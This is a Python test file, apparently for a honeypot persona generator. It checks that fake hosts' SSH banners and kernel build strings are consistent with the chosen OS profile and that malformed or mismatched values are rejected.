    good.write_text('os_profile: ubuntu-22.04\nssh_banner: "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18"\n', encoding="utf-8")
    assert load_persona(good).ssh_banner.endswith("0.18")
    for banner in ("SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u10", "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10\\nx", "OpenSSH_8.9p1"):
        bad = tmp_path / "bad.yaml"
        bad.write_text(f'os_profile: ubuntu-22.04\nssh_banner: "{banner}"\n', encoding="utf-8")
        with pytest.raises(ValueError):
            load_persona(bad)


def test_kernel_draws_a_current_build_that_predates_boot_and_pins_reproduce() -> None:
    """Fresh personas run a real current kernel that was published before the
    host booted; a pinned release (refreshed or frozen legacy) resolves to the
    same strings, and uname -v never exceeds the kernel's 64-byte limit."""
    import dataclasses

    from veneer.os_versions import KERNEL_BUILDS, KERNEL_CURRENT

    now = 1_800_000_000
    for osp in ("ubuntu-22.04", "ubuntu-24.04", "debian-12"):
        for seed in ("a" * 32, "b" * 32, "c" * 32, "d" * 32):
            osi = resolve_profile(PersonaSpec(seed=seed, os_profile=osp), now=now)["os"]
            entry = KERNEL_BUILDS[osp][osi["kernel_version"]]
            assert osi["kernel_build_string"] == entry[0][:64]
            assert (osi["kernel_builder"], osi["kernel_compiler"]) == entry[1:3]
            if osi["kernel_version"] in KERNEL_CURRENT[osp][1:]:
                assert entry[3] < now - osi["boot_offset"]

    spec = PersonaSpec(seed="e" * 32, os_profile="ubuntu-22.04", kernel="5.15.0-125-generic")
    osi = resolve_profile(spec, now=now)["os"]
    assert osi["kernel_build_string"] == "#135-Ubuntu SMP Fri Sep 27 13:53:58 UTC 2024"
    # Kernels drawn before the table existed resolve to their real build host.
    assert osi["kernel_builder"] == "buildd@lcy02-amd64-040"
    rocky = resolve_profile(PersonaSpec(seed="e" * 32, os_profile="rocky-9"), now=now)["os"]
    assert rocky["kernel_builder"] == rocky["kernel_compiler"] == ""  # no table: synthesised by decoys
    hwe = resolve_profile(dataclasses.replace(spec, kernel="6.8.0-45-generic"), now=now)["os"]
    assert len(hwe["kernel_build_string"]) == 64 and hwe["kernel_build_string"].endswith("UTC 2")
    with pytest.raises(ValueError, match="not a known"):
        resolve_profile(dataclasses.replace(spec, kernel="5.15.0-1-generic"), now=now)


def test_pinned_kernel_must_be_a_release_of_the_os(tmp_path: Path) -> None:
    for kernel in ("6.1.0-61-amd64", "5.15.0-125-generic\nx", "latest"):
        bad = tmp_path / "bad.yaml"
        bad.write_text(f'os_profile: ubuntu-22.04\nkernel: "{kernel}"\n', encoding="utf-8")
        with pytest.raises(ValueError):
            load_persona(bad)
